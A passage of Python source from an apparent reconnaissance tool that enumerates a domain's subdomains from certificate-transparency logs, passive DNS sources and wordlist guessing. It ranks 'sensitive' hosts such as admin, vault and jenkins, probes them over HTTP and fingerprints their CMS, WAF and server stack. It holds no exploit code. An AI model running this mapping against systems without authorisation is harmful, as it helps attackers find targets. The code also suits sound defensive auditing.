#   crt.name     free subdomain index built from CT logs (apex only, 100/day/IP)
# Pick them with KUMO_CT_SOURCES (comma list, empty or "none" turns them off).
_CT_SOURCES_DEFAULT = ("certspotter", "shodan-ctl", "crt.name")


def _env_int(name, default, lo=None, hi=None):
    """An int from the environment; a bad or empty value falls back to default."""
    try:
        v = int(str(os.environ.get(name, "")).strip())
    except (TypeError, ValueError):
        v = default
    if lo is not None:
        v = max(lo, v)
    if hi is not None:
        v = min(hi, v)
    return v


def _ct_enabled():
    raw = os.environ.get("KUMO_CT_SOURCES")
    if raw is None:
        return list(_CT_SOURCES_DEFAULT)
    raw = raw.strip().lower()
    if raw in ("", "none", "off", "0"):
        return []
    return [x.strip() for x in raw.split(",") if x.strip() in _CT_SOURCES_DEFAULT]


def _ct_collect(raw_names, suffix):
    """
    (names, wildcard zones) under suffix from a list of raw DNS names.
    Some indexes answer with labels only ("api", "api.dev"): when not one
    item in the answer ends with the suffix, every item is read as a label.
    """
    suffix = str(suffix or "").strip().lower().rstrip(".")
    items = []
    for raw in raw_names or []:
        n = str(raw or "").strip().lower().rstrip(".")
        if n and re.fullmatch(r"(\*\.)?[a-z0-9_\-]+(\.[a-z0-9_\-]+)*", n):
            items.append(n)
    labels_only = bool(items) and not any(i == suffix or i.endswith("." + suffix) for i in items)
    names, zones = set(), set()
    for n in items:
        wild = n.startswith("*.")
        if wild:
            n = n[2:]
        if labels_only:
            n = n + "." + suffix
        if not n.endswith("." + suffix):
            continue
        if wild:
            zones.add(n)
        names.add(n)
    return names, zones


def _certspotter_names(domain, pages=None):
    """Cert Spotter issuances for domain and every name under it. Returns (names, zones, status, complete)."""
    pages = pages or _env_int("KUMO_CERTSPOTTER_PAGES", 3, 1, 20)
    key = os.environ.get("CERTSPOTTER_API_KEY", "").strip()
    headers = {"Accept": "application/json"}
    if key:
        headers["Authorization"] = f"Bearer {key}"
    raw, after, ok, complete = [], None, False, False
    for _ in range(max(1, pages)):
        url = (f"https://api.certspotter.com/v1/issuances?domain={domain}"
               f"&include_subdomains=true&expand=dns_names")
        if after:
            url += f"&after={after}"
        r = req(url, timeout=20, headers=headers)
        if not r:
            break
        try:
            data = r.json()
        except Exception:
            break
        if not isinstance(data, list):
            break
        ok = True
        if not data:
            complete = True
            break
        for item in data:
            if isinstance(item, dict):
                dn = item.get("dns_names")
                if isinstance(dn, str):
                    dn = [dn]
                if isinstance(dn, list):
                    raw.extend(x for x in dn if isinstance(x, str))
        nxt = data[-1].get("id") if isinstance(data[-1], dict) else None
        if not nxt or nxt == after:
            break                       # cannot page further: the answer may be cut short
        after = nxt
    names, zones = _ct_collect(raw, domain)
    return names, zones, ("ok" if ok else "error"), complete


def _shodan_ctl_names(domain):
    """Hostnames Shodan's CT mirror holds for the domain. Returns (names, zones, status)."""
    r = req(f"https://ctl.shodan.io/api/v1/domain/{domain}/hostnames", timeout=20,
            headers={"Accept": "application/json"})
    if not r:
        return set(), set(), "error"
    try:
        data = r.json()
    except Exception:
        return set(), set(), "error"
    raw = []
    if isinstance(data, dict):
        data = next((data[k] for k in ("hostnames", "subdomains", "data", "results", "names")
                     if isinstance(data.get(k), list)), None)
    if isinstance(data, list):
        for item in data:
            if isinstance(item, str):
                raw.append(item)
            elif isinstance(item, dict):
                raw.append(item.get("hostname") or item.get("name") or item.get("subdomain") or "")
    else:
        return set(), set(), "error"
    names, zones = _ct_collect(raw, domain)
    return names, zones, "ok"


_CT_MESSAGE_WORDS = {"error", "forbidden", "unauthorized", "denied", "ratelimited", "rate_limited",
                     "invalid", "notfound", "not_found", "busy", "unavailable", "timeout", "null", "none"}

def _crtname_names(domain):
    """crt.name index for an apex (eTLD+1 only). Plain text, one name per line."""
    r = req(f"https://crt.name/v1/search?apex={domain}", timeout=20, headers={"Accept": "text/plain"})
    if not r:
        return set(), set(), "error"
    text = r.text or ""
    if text.lstrip().startswith(("{", "[")):
        try:
            data = r.json()
            items = data if isinstance(data, list) else next(
                (v for v in data.values() if isinstance(v, list)), None)
            if items is None:
                return set(), set(), "error"
            raw = [i if isinstance(i, str) else (i.get("subdomain") or i.get("name") or i.get("hostname") or "")
                   for i in items if isinstance(i, (str, dict))]
        except Exception:
            return set(), set(), "error"
    elif "<" in text[:500]:
        return set(), set(), "error"
    else:
        raw = []
        for line in text.splitlines():
            parts = line.split()
            if not parts:
                continue
            # "name" or "name first-seen-date"; anything else is a message, not a list
            if len(parts) > 2 or (len(parts) == 2 and not re.match(r"^\d{4}(\D|$)", parts[1])):
                return set(), set(), "error"
            raw.append(parts[0])
        if len(raw) == 1 and raw[0].strip(".").lower() in _CT_MESSAGE_WORDS:
            return set(), set(), "error"
    names, zones = _ct_collect(raw, domain)
    return names, zones, "ok"


def _ct_sources(domain):
    """
    The extra CT indexes for one domain, fetched in parallel once per scan:
    {source: {"names": set, "zones": set, "status": "ok"|"error", "complete": bool}}
    """
    def _get():
        enabled = _ct_enabled()
        jobs = {
            "certspotter": lambda: _certspotter_names(domain),
            "shodan-ctl": lambda: _shodan_ctl_names(domain) + (True,),
            "crt.name": lambda: _crtname_names(domain) + (True,),
        }
        out = {}
        if not enabled:
            return out
        with concurrent.futures.ThreadPoolExecutor(max_workers=len(enabled)) as ex:
            futs = {k: ex.submit(jobs[k]) for k in enabled}
            for k, f in futs.items():
                try:
                    names, zones, status, complete = f.result()
                except Exception:
                    names, zones, status, complete = set(), set(), "error", False
                out[k] = {"names": names, "zones": zones, "status": status, "complete": complete}
        return out
    return _once(("ctsources", domain), _get)


def _deep_zones(domain, names, wildcard_zones=(), limit=8, skip=()):
    """
    The labels under the apex most worth opening: busy parents of deep names,
    zones with a wildcard certificate, and environment-like labels.
    """
    score = {}
    reasons = {}
    for n in names:
        rel = n[: -len(domain) - 1] if n.endswith("." + domain) else ""
        parts = rel.split(".")
        for i in range(1, len(parts)):                  # every parent of a deep name
            z = ".".join(parts[i:]) + "." + domain
            score[z] = score.get(z, 0) + 2
            reasons.setdefault(z, set()).add("has deep names")
        if len(parts) == 1 and parts[0] in _ZONE_HINTS:
            z = n
            score[z] = score.get(z, 0) + 1
            reasons.setdefault(z, set()).add("environment label")
    for z in wildcard_zones:
        if z != domain and z.endswith("." + domain):
            score[z] = score.get(z, 0) + 6
            reasons.setdefault(z, set()).add("wildcard certificate")
    ranked = sorted((z for z in score if z not in skip and not _excluded(z)),
                    key=lambda z: (-score[z], z.count("."), z))
    return [{"zone": z, "score": score[z], "reasons": sorted(reasons[z])} for z in ranked[:limit]]


def _expand_zone(zone, domain, crt_ok=True, words=_DEEP_WORDS, ct_full=None):
    """
    Names under one zone: zone-only certificate logs and a short wordlist.
    A zone query is only sent to a CT source whose apex answer was missing or
    cut short (ct_full lists the sources that already gave the whole apex).
    """
    found, src = set(), {}
    ct_full = set(ct_full or ())
    if not crt_ok:
        try:
            r = req(f"https://crt.sh/?q=%.{zone}&output=json", timeout=25)
            names, _z = _crtsh_names(r.json() if r else [], zone)
            for n in names:
                found.add(n)
                src[n] = "crt.sh (zone)"
        except Exception:
            pass
    if "certspotter" in _ct_enabled() and "certspotter" not in ct_full:
        try:
            names, _z, _st, _c = _certspotter_names(zone, pages=1)
            for n in names:
                found.add(n)
                src.setdefault(n, "certspotter (zone)")
        except Exception:
            pass
    if "shodan-ctl" in _ct_enabled() and "shodan-ctl" not in ct_full:
        try:
            names, _z, _st = _shodan_ctl_names(zone)
            for n in names:
                found.add(n)
                src.setdefault(n, "shodan-ctl (zone)")
        except Exception:
            pass
    prof = _wildcard_profile(zone)
    cands = [f"{w}.{zone}" for w in words]

    def _try(name):
        ips = _host_ips(name)
        return name if ips and not _wildcard_hit(ips, prof) else None

    with concurrent.futures.ThreadPoolExecutor(max_workers=30) as ex:
        for n in ex.map(_try, cands):
            if n:
                found.add(n)
                src.setdefault(n, "zone wordlist")
    return {"zone": zone, "names": sorted(found), "sources": src, "wildcard": prof["wildcard"]}


def _deep_discovery(domain, names, wildcard_zones=(), crt_ok=True, ct_full=None):
    """Open the busiest zones (and the zones found inside them, up to KUMO_DEEP_LEVELS)."""
    max_zones = _env_int("KUMO_DEEP_ZONES", 8, 0, 50)
    levels = _env_int("KUMO_DEEP_LEVELS", 2, 1, 4)
    out = {"zones": [], "new": [], "sources": {}}
    if max_zones <= 0:
        return out
    known = set(names)
    opened = set()
    frontier = _deep_zones(domain, known, wildcard_zones, limit=max_zones)
    for level in range(levels):
        if not frontier or len(opened) >= max_zones:
            break
        batch = [z for z in frontier if z["zone"] not in opened][: max_zones - len(opened)]
        with concurrent.futures.ThreadPoolExecutor(max_workers=4) as ex:
            results = list(ex.map(lambda z: _expand_zone(z["zone"], domain, crt_ok, ct_full=ct_full), batch))
        level_new = set()
        for z, res in zip(batch, results):
            opened.add(z["zone"])
            new = [n for n in res["names"] if n not in known]
            out["zones"].append({**z, "level": level + 1, "found": len(res["names"]), "new": len(new),
                                 "wildcard": res["wildcard"]})
            for n in new:
                known.add(n)
                level_new.add(n)
                out["sources"][n] = res["sources"].get(n, "zone wordlist")
        out["new"] += sorted(level_new)
        # zones inside what was just found
        frontier = [z for z in _deep_zones(domain, level_new, (), limit=max_zones, skip=opened)
                    if "has deep names" in z["reasons"]]
    return out


def _scan_subdomains_raw(domain):
    """
    Aggregate subdomains from 8 free passive sources (no API keys needed):
      1. crt.sh   — certificate transparency logs
      2. Cert Spotter, Shodan CT mirror, crt.name — more CT indexes
      3. HackerTarget — hostsearch API
      4. RapidDNS — web scrape
      5. AlienVault OTX — passive DNS
      6. Shodan InternetDB — hostnames seen on the domain's own IPs
    Then resolve all unique results in parallel.
    """
    subs = set()
    sources_used = []
    sources_failed = []
    # Which source produced each name, so a questionable entry can be traced
    # back rather than appearing in one undifferentiated list.
    attribution = {}

    def _add(name, source):
        name = (name or "").strip().lower().rstrip(".").lstrip("*.")
        if _excluded(name):
            return False
        if name and name.endswith(f".{domain}") and name != domain:
            subs.add(name)
            attribution.setdefault(name, [])
            if source not in attribution[name]:
                attribution[name].append(source)
            return True
        return False

    # --- Source 1: crt.sh (fetched once per scan, shared with scan_crtsh) ---
    _crt = _crtsh_entries(domain)
    _crt_names, _wild_zones = _crtsh_names(_crt, domain)
    if _crt is not None:
        for name in _crt_names:
            _add(name, "crt.sh")
        sources_used.append("crt.sh")
    else:
        sources_failed.append("crt.sh")

    # --- More CT indexes (Cert Spotter, Shodan CT mirror, crt.name) ---
    _wild_zones = set(_wild_zones)
    _ct_full = set()
    _ct_counts = {}
    try:
        _ct = _ct_sources(domain)
    except Exception:
        _ct = {}
    for _src, _res in _ct.items():
        if _res["status"] == "ok":
            _ct_counts[_src] = sum(1 for _n in _res["names"] if _add(_n, _src))
            _wild_zones |= _res["zones"]
            sources_used.append(_src)
            if _res.get("complete"):
                _ct_full.add(_src)
        else:
            sources_failed.append(_src)

    # --- Source 2: HackerTarget hostsearch (free tier, no key) ---
    try:
        r = req(f"https://api.hackertarget.com/hostsearch/?q={domain}", timeout=15)
        if r and r.text and "error" not in r.text.lower()[:30]:
            for line in r.text.strip().split("\n"):
                parts = line.split(",")
                if parts:
                    name = parts[0].strip().lower()
                    _add(name, "hackertarget")
            sources_used.append("hackertarget")
        else:
            sources_failed.append("hackertarget")
    except Exception:
        sources_failed.append("hackertarget")

    # --- Source 3: RapidDNS ---
    try:
        r = req(f"https://rapiddns.io/subdomain/{domain}?full=1", timeout=15,
                headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"})
        if r:
            found = re.findall(r'<td>([a-zA-Z0-9\-\.]+\.' + re.escape(domain) + r')</td>', r.text)
            for name in found:
                _add(name, "rapiddns")
            sources_used.append("rapiddns")
        else:
            sources_failed.append("rapiddns")
    except Exception:
        sources_failed.append("rapiddns")

    # --- Source 4: AlienVault OTX passive DNS ---
    try:
        r = req(f"https://otx.alienvault.com/api/v1/indicators/domain/{domain}/passive_dns", timeout=15)
        if r:
            data = r.json()
            for entry in data.get("passive_dns", []):
                _add(entry.get("hostname", ""), "alienvault")
            sources_used.append("alienvault")
        else:
            sources_failed.append("alienvault")
    except Exception:
        sources_failed.append("alienvault")

    # --- Source 5: Shodan InternetDB (free, no API key) ---
    # Reads the hostnames InternetDB reports for the domain's own IPs. Already
    # filtered to names under the target domain, because an IP's hostname list
    # can contain other tenants on shared hosting or a CDN edge.
    _shodan_before = len(subs)
    try:
        _sh_names, _sh_status = _shodan_internetdb_hostnames(domain)
        for _h in _sh_names:
            _add(_h, "shodan-internetdb")
        if _sh_status == "ok":
            sources_used.append("shodan-internetdb")
        else:
            sources_failed.append("shodan-internetdb")
    except Exception:
        sources_failed.append("shodan-internetdb")
    _shodan_new = len(subs) - _shodan_before

    # --- Subdomains of subdomains: open the busiest zones ---
    try:
        deep = _deep_discovery(domain, set(subs), _wild_zones, crt_ok=_crt is not None, ct_full=_ct_full)
    except Exception as _e:
        deep = {"zones": [], "new": [], "sources": {}, "error": str(_e)}
    for _n in deep["new"]:
        _add(_n, "deep:" + deep["sources"].get(_n, "zone wordlist"))
    if deep["zones"]:
        sources_used.append("deep-zones")

    subs = sorted(subs)

    # --- Resolve all found subdomains in parallel ---
    sensitive_prefixes = {
        "admin", "api", "dev", "staging", "stg", "test", "vpn", "mail", "ftp",
        "db", "database", "jenkins", "gitlab", "jira", "internal", "intranet",
        "portal", "grafana", "kibana", "elastic", "mongo", "redis", "backup",
        "old", "legacy", "beta", "uat", "phpmyadmin", "cpanel", "webmail",
        "sso", "auth", "login", "docker", "k8s", "confluence", "vault",
        "secrets", "prod", "production", "mgmt", "management", "remote", "rdp",
        "ssh", "git", "ci", "cd", "build", "registry", "sentry",
    }

    # Wildcard DNS makes every name "resolve"; those hits are kept in the list
    # (they came from a real source) but flagged and left out of the counts.
    wprof = _wildcard_profile(domain)

    def resolve_sub(sub):
        ips = _host_ips(sub)
        if not ips:
            return {"subdomain": sub, "ip": "-", "ips": [], "alive": False, "sensitive": False}
        prefix = sub.replace(f".{domain}", "").split(".")[-1]
        wc = _wildcard_hit(ips, wprof)
        return {"subdomain": sub, "ip": ips[0], "ips": ips, "alive": not wc,
                "wildcard": wc, "sensitive": (prefix in sensitive_prefixes) and not wc}

    resolved = []
    # deep names were found by resolving them, so they always fit under the cap
    _deep_set = set(deep["new"])
    _to_resolve = [x for x in subs if x not in _deep_set][:300] + sorted(_deep_set)[:200]
    with concurrent.futures.ThreadPoolExecutor(max_workers=50) as ex:
        resolved = list(ex.map(resolve_sub, _to_resolve))

    alive = [r for r in resolved if r["alive"]]
    sensitive = [r for r in alive if r["sensitive"]]

    # --- Also pull Certificate Transparency logs (crt.sh) ---
    # Merged here so we have one unified subdomain card
    ct_total = 0
    ct_sensitive = []
    try:
        ct_data = scan_crtsh(domain)
        ct_total = ct_data.get("total", 0)
        # Add any CT-only subs not already in our list
        ct_subs = set(ct_data.get("subdomains", []))
        existing = set(subs)
        ct_only = ct_subs - existing
        if ct_only:
            with concurrent.futures.ThreadPoolExecutor(max_workers=30) as ex:
                ct_resolved = list(ex.map(resolve_sub, sorted(ct_only)[:100]))
            resolved.extend(ct_resolved)
            alive = [r for r in resolved if r["alive"]]
            sensitive = [r for r in alive if r["sensitive"]]
            subs = list(existing | ct_subs)
        ct_sensitive = [s["subdomain"] for s in ct_data.get("sensitive", [])]
    except Exception:
        pass

    # ── Live check: what each alive name actually serves ──
    # Sensitive names first, so the cap never drops the interesting ones.
    _probe_cap = _env_int("KUMO_PROBE_MAX", 80, 0)
    _order = sorted(alive, key=lambda r: (not r["sensitive"], r["subdomain"]))[:_probe_cap]
    with concurrent.futures.ThreadPoolExecutor(max_workers=20) as ex:
        for row, pr in zip(_order, ex.map(lambda r: _http_probe(r["subdomain"], timeout=5), _order)):
            row["http"] = {k: pr[k] for k in ("status", "title", "server", "url", "platforms")}
    live_http = [r for r in alive if (r.get("http") or {}).get("status")]

    return {
        "wildcard_detected": wprof["wildcard"],
        "wildcard_ips": sorted(wprof["ips"]),
        "live_http": len(live_http),
        "total":         len(subs),
        "alive_count":   len(alive),
        "subdomains":    subs,
        "resolved":      resolved,
        "sensitive":     sensitive,
        "sources_used":  sources_used,
        "sources_failed": sources_failed,
        "ct_total":      ct_total,
        "ct_sensitive":  ct_sensitive,
        # Which source produced each name. An entry that looks wrong can be
        # traced to where it came from instead of being guessed at.
        "attribution":   attribution,
        "source_counts": {
            src: sum(1 for srcs in attribution.values() if src in srcs)
            for src in sorted({s for srcs in attribution.values() for s in srcs})
        },
        # Names that only one source knew: what each source really adds.
        "source_unique": {
            src: sum(1 for srcs in attribution.values() if srcs == [src])
            for src in sorted({s for srcs in attribution.values() for s in srcs})
        },
        "shodan_new":    _shodan_new,
        "deep_zones":    deep["zones"],
        "deep_new":      len(deep["new"]),
        "wildcard_cert_zones": sorted(_wild_zones),
    }


# ═══════════════════════════════════════════════════════════════
# MODULE: WHATWEB (tool + Python fallback)
# ═══════════════════════════════════════════════════════════════

def scan_whatweb(domain):
    """
    Run WhatWeb binary if installed, else fall back to a deep
    pure-Python fingerprinter with 80+ signatures.
    """
    import subprocess
    import shutil

    whatweb_bin = shutil.which("whatweb")
    if whatweb_bin:
        try:
            cmd = [whatweb_bin, "--color=never", "--no-errors", "-a", "3"]
            if http_profile(domain):
                cmd += ["--user-agent", profile_user_agent(domain)]
                for name, value in profile_headers(domain).items():
                    cmd += ["--header", f"{name}:{value}"]
            result = subprocess.run(
                cmd + [f"https://{domain}"],
                capture_output=True, text=True, timeout=30
            )
            output = result.stdout.strip() or result.stderr.strip()
            # Also parse into structured data
            detected = _parse_whatweb_output(output)
            return {
                "source": "whatweb_binary",
                "raw": output[:3000],
                "detected": detected,
            }
        except subprocess.TimeoutExpired:
            pass
        except Exception:
            pass

    # --- Pure Python fallback ---
    return _whatweb_python(domain)


def _parse_whatweb_output(output):
    """Extract plugin names from whatweb raw output into a list."""
    detected = []
    # WhatWeb output: URL [status] Plugin[version], Plugin2, ...
    match = re.search(r'\[[\d]+\]\s*(.*)', output)
    if match:
        plugins_raw = match.group(1)
        for plugin in re.findall(r'([A-Za-z0-9_\-\.]+)(?:\[([^\]]*)\])?', plugins_raw):
            name, version = plugin
            if name and len(name) > 2:
                entry = name
                if version:
                    entry += f" [{version}]"
                detected.append(entry)
    return detected


# Platform fingerprints, shared by the whatweb module and the CMS deep scan
# so both agree on what a platform is. Every pattern is structural: an asset
# path, a JS global, a header or a cookie. A product's name in page text is
# prose -- a blog comparing platforms, or a host selling them, prints every
# brand here -- so no pattern matches a bare name. Scope prefixes:
#   ("h", ...) headers and cookies only
#   ("b", ...) body only
#   plain str  either
_WW_CMS_SIGS = {
    "WordPress":          [r'wp-content/', r'wp-includes/', r'wp-json'],
    "WordPress (login)":  [r'wp-login\.php'],
    "Drupal":             [r'sites/default/files', r'Drupal\.settings', r'/misc/drupal\.js'],
    "Joomla":             [r'/media/jui/', r'/components/com_', r'/media/system/js/',
                           ("b", r'name=["\']generator["\'][^>]*Joomla')],
    "Shopify":            [r'cdn\.shopify\.com', r'Shopify\.theme'],
    "Wix":                [r'static\.wixstatic\.com', ("h", r'X-Wix-')],
    "Squarespace":        [r'static\.squarespace\.com', r'squarespace-cdn\.com',
                           ("b", r'name=["\']generator["\'][^>]*Squarespace')],
    "Webflow":            [r'assets[\-.]website\.files\.com', r'uploads-ssl\.webflow\.com',
                           r'\.webflow\.io',
                           ("b", r'name=["\']generator["\'][^>]*Webflow')],
    "Magento":            [r'Mage\.Cookies', r'/skin/frontend/', r'var BLANK_URL',
                           r'/static/version\d{6,}/frontend/', r'data-mage-init=',
                           ("h", r'X-Magento-(?:Cache|Tags|Vary)'),
                           ("h", r'mage-cache-sessid')],
    # The 1.6-era signature (blockcart + `var prestashop`) misses every modern
    # shop, so the deep scan found PrestaShop while the fingerprint table said
    # nothing and the two disagreed. All structural: native modules are named
    # ps_*, and the front office sets a window.prestashop object.
    "PrestaShop":         [r'/modules/ps_[a-z]{4,}/', r'/modules/blockcart/',
                           r'(?:window|var)\s*\.?\s*prestashop\s*=',
                           r'/themes/_core/js/',
                           ("h", r'PrestaShop-\w+')],
    "OpenCart":           [r'catalog/view/theme', r'route=common/home'],
    "Ghost":              [r'/ghost/api/', ("b", r'content=["\']Ghost\s')],
    "Typo3":              [r'typo3temp/', r'typo3conf/'],
    "MODX":               [r'modx-Revolution', r'MODx\.'],
    # not r'october/' -- that matches any URL holding a month name
    "October CMS":        [r'/modules/system/assets/', r'/plugins/\w+/\w+/assets/',
                           ("b", r'name=["\']generator["\'][^>]*October')],
}

_WW_ECOM_SIGS = {
    "WooCommerce":        [r'/plugins/woocommerce/', r'wc-ajax=', r'wp-json/wc/'],
    "BigCommerce":        [r'cdn\d*\.bigcommerce\.com', r'cdn\.bcapp\.dev'],
    "Ecwid":              [r'app\.ecwid\.com', r'Ecwid\.init'],
    "Stripe":             [r'js\.stripe\.com'],
    "PayPal":             [r'paypal\.com/sdk', r'paypalobjects\.com'],
}

# The platforms scan_cms can actually go deep on. Anything else that is
# fingerprinted gets reported as identified-but-not-deep-scanned, so a
# Magento site is never mistaken for a site with nothing to check.
_CMS_DEEP_SCANNED = {"WordPress", "Joomla", "Drupal", "PrestaShop", "Magento"}


# The full whatweb signature table, at module level so the browser-extension
# extractor can read it. It was function-local, which meant the extractor had
# to literal_eval it; once the CMS entries moved out to their own constants the
# table stopped being a literal and the extension silently lost it.
_WW_SIGNATURES = {
    "CMS": _WW_CMS_SIGS,
    "E-Commerce": _WW_ECOM_SIGS,
    "Frontend Framework": {
        "React":              [r'react\.production\.min', r'__REACT_DEVTOOLS', r'_reactFiber'],
        "Vue.js":             [r'vue\.min\.js', r'Vue\.component\(', r'__vue__'],
        "Angular":            [r'ng-version=', r'angular\.min\.js', r'ng-app='],
        "Next.js":            [r'__NEXT_DATA__', r'/_next/static/'],
        "Nuxt.js":            [r'__NUXT__', r'_nuxt/'],
        "Svelte":             [r'__svelte', r'svelte-'],
        "Ember.js":           [r'ember\.min\.js', r'Ember\.Application'],
        "Backbone.js":        [r'(?:src|href)=["\'][^"\']*backbone(?:\.min)?\.js',
                               r'Backbone\.Model|Backbone\.View'],
        "jQuery":             [r'jquery[\.\-][\d]', r'jquery\.min\.js'],
        "Bootstrap":          [r'bootstrap\.min\.css', r'bootstrap\.min\.js', r'class="container"'],
        "Tailwind CSS":       [r'tailwindcss', r'class="[^"]*(?:flex|grid|px-|py-|text-)[^"]*"'],
        "Material UI":        [r'material-ui', r'MuiButton', r'@mui/'],
        "HTMX":               [r'htmx\.org', r'hx-get='],
    },
    "JavaScript Libraries": {
        "Lodash":             [r'lodash\.min\.js', r'_\.VERSION'],
        "Moment.js":          [r'moment\.min\.js', r'moment\.utc'],
        "Axios":              [r'axios\.min\.js'],
        "D3.js":              [r'd3\.min\.js', r'd3-selection'],
        "Chart.js":           [r'chart\.min\.js', r'Chart\.register'],
        "Three.js":           [r'three\.min\.js', r'THREE\.WebGLRenderer'],
        "Socket.io":          [r'socket\.io\.js', r'socket\.io/socket\.io'],
        "Alpine.js":          [r'alpinejs', r'x-data='],
    },
    "Server / Language": {
        # A runtime proves itself with its header or its session cookie.
        # Article text quotes "X-Powered-By: Express" and names files like
        # settings.php, so those patterns are scoped away from the body;
        # a .php in an href or form action is still real evidence.
        "PHP":                [("h", r'PHPSESSID|X-Powered-By:[^\n]*PHP'),
                               ("b", r'(?:href|src|action)=["\'][^"\']*\.php')],
        "ASP.NET":            [r'__VIEWSTATE', r'__EVENTVALIDATION',
                               ("h", r'X-AspNet-Version|ASP\.NET_SessionId')],
        "ASP.NET MVC":        [r'__RequestVerificationToken',
                               ("h", r'X-AspNetMvc-Version')],
        "Java / JSP":         [("h", r'JSESSIONID'),
                               ("b", r'(?:href|src|action)=["\'][^"\']*\.jsp')],
        "Ruby on Rails":      [("h", r'_session_id|X-Runtime')],
        "Django":             [r'csrfmiddlewaretoken', ("h", r'csrftoken')],
        "Flask":              [("h", r'Werkzeug/|session=eyJ')],
        "Laravel":            [("h", r'laravel_session|XSRF-TOKEN')],
        "Express.js":         [("h", r'X-Powered-By:\s*Express')],
        "Node.js":            [("h", r'X-Powered-By:\s*Node')],
        "Python":             [("h", r'X-Powered-By:[^\n]*Python|Server:[^\n]*gunicorn')],
    },
    "CDN / Hosting": {
        # An edge provider proves itself with the headers and cookies it
        # adds, not with its name in the page. Body matches here are left
        # to asset hostnames, which a site cannot mention by accident.
        "Cloudflare":         [("h", r'cf-ray'), ("h", r'cf-cache-status'),
                               ("h", r'__cf[a-z]*uid|__cflb|cf_clearance'),
                               r'/cdn-cgi/(?:scripts|challenge-platform)/'],
        "AWS CloudFront":     [r'cloudfront\.net', ("h", r'X-Amz-Cf-Id')],
        "AWS S3":             [r's3[.\-][\w\-]*\.?amazonaws\.com',
                               ("h", r'AmazonS3')],
        "Fastly":             [("h", r'Fastly-|X-Served-By:\s*cache-'),
                               r'fastly\.net'],
        "Akamai":             [r'akamaiedge\.net|akamaihd\.net',
                               ("h", r'X-Akamai|AkamaiGHost')],
        "Vercel":             [r'vercel\.app', ("h", r'x-vercel-')],
        "Netlify":            [r'netlify\.app', ("h", r'x-nf-request-id|Server:\s*Netlify')],
        "GitHub Pages":       [r'github\.io'],
        "Heroku":             [r'heroku\.com', r'herokuapp\.com'],
        "DigitalOcean":       [r'digitaloceanspaces\.com'],
        "Azure":              [r'azurewebsites\.net', r'azure\.com'],
        "Google Cloud":       [r'storage\.googleapis\.com', r'appspot\.com'],
    },
    "Analytics / Marketing": {
        "Google Analytics":   [r'google-analytics\.com/analytics', r'gtag\('],
        "Google Tag Manager": [r'googletagmanager\.com'],
        "Facebook Pixel":     [r'connect\.facebook\.net', r'fbq\('],
        "Hotjar":             [r'hotjar\.com', r'hjid'],
        "Mixpanel":           [r'mixpanel\.com', r'mixpanel\.track'],
        "Segment":            [r'segment\.com', r'analytics\.js'],
        "Intercom":           [r'intercom\.io', r'Intercom\('],
        "HubSpot":            [r'hubspot\.com', r'hs-scripts'],
        "Drift":              [r'drift\.com', r'driftt\.com'],
        "Zendesk":            [r'zdassets\.com', r'zendesk\.com/embeddable'],
        "Crisp":              [r'crisp\.chat'],
        "Tawk.to":            [r'embed\.tawk\.to'],
    },
    "Security": {
        "Cloudflare WAF":     [("h", r'cf-ray')],
        "reCAPTCHA":          [r'recaptcha\.net', r'g-recaptcha'],
        "hCaptcha":           [r'hcaptcha\.com'],
        "Sucuri WAF":         [("h", r'x-sucuri-id|x-sucuri-cache'),
                               r'sucuri\.net'],
        "Imperva / Incapsula": [("h", r'incap_ses|visid_incap|X-Iinfo|X-CDN:\s*Incapsula'),
                                r'/_Incapsula_Resource'],
        "Wordfence":          [r'/plugins/wordfence/',
                               ("h", r'x-wf-|wfwaf-|wordfence-waf')],
        "ModSecurity":        [r'Mod_Security', r'NOYB'],
    },
    "Authentication": {
        "Auth0":              [r'auth0\.com', r'cdn\.auth0\.com'],
        "Okta":               [r'okta\.com', r'oktacdn\.com'],
        "Keycloak":           [r'/auth/realms/',
                               r'/realms/[^/"\']+/protocol/openid-connect'],
        "Firebase Auth":      [r'firebase\.googleapis\.com', r'firebaseapp\.com'],
        "AWS Cognito":        [r'cognito-idp', r'amazoncognito\.com'],
        "OneLogin":           [r'onelogin\.com'],
    },
    "Monitoring / APM": {
        "Sentry":             [r'sentry\.io', r'sentry_key'],
        "Datadog":            [r'datadoghq\.com', r'ddtrace'],
        "New Relic":          [r'newrelic\.com', r'nr-data\.net'],
        "Dynatrace":          [r'dynatrace\.com', r'ruxitagentjs'],
        "Elastic APM":        [r'elastic\.co/guide/en/apm'],
    },
    "API / Backend": {
        "GraphQL":            [r'(?:src|href|action|url)["\'\s:=]+[^"\'\s]*/graphql',
                               r'__schema|graphiql'],
        "REST API":           [r'/api/v[0-9]', ("h", r'application/json')],
        "gRPC-Web":           [("h", r'application/grpc-web')],
        "WebSocket":          [r'new\s+WebSocket\s*\(', r'wss?://[^"\'\s]+'],
        "Swagger / OpenAPI":  [r'swagger-ui', r'openapi\.json', r'api-docs'],
    },
}


def _header_lines(headers, cookies=None):
    r"""
    Headers as the wire writes them: "Key: value" per line.

    str(dict) renders {'Server': 'gunicorn'}, where the key is quoted and the
    colon sits outside it, so a pattern like r'Server:\s*gunicorn' never
    matches. Every header-scoped signature written in Header: value form was
    therefore dead -- found by comparing against the browser port, which built
    this blob correctly, on a live pypi.org.
    """
    out = []
    try:
        for k, v in (headers or {}).items():
            out.append(f"{k}: {v}")
    except Exception:
        pass
    if cookies:
        try:
            items = cookies.items() if hasattr(cookies, "items") else []
            for k, v in items:
                out.append(f"Set-Cookie: {k}={v}")
        except Exception:
            pass
    return "\n".join(out)


def _platform_fingerprint(body, headers, cookies=""):
    """
    Identify CMS / storefront platforms from one already-fetched response.

    Takes a response that has been fetched, so the CMS module and the whatweb
    module can share a single homepage request instead of each making one.
    Returns a sorted list of platform names.
    """
    header_blob = _header_lines(headers, cookies)
    combined = body + str(headers)
    out = []
    for table in (_WW_CMS_SIGS, _WW_ECOM_SIGS):
        for name, pats in table.items():
            for p in pats:
                if isinstance(p, tuple):
                    hay = header_blob if p[0] == "h" else body
                    pat = p[1]
                else:
                    hay, pat = combined, p
                if re.search(pat, hay, re.IGNORECASE):
                    out.append(name)
                    break
    # "WordPress (login)" only adds a detail to WordPress
    if "WordPress (login)" in out and "WordPress" in out:
        out.remove("WordPress (login)")
    return sorted(set(out))


def _whatweb_python(domain):
    """Deep Python-based tech fingerprinter — 80+ signatures."""
    if not HAS_REQUESTS:
        return {"error": "requests required", "source": "python_fallback"}

    resp = None
    final_url = ""
    for scheme in ["https", "http"]:
        try:
            resp = requests.get(
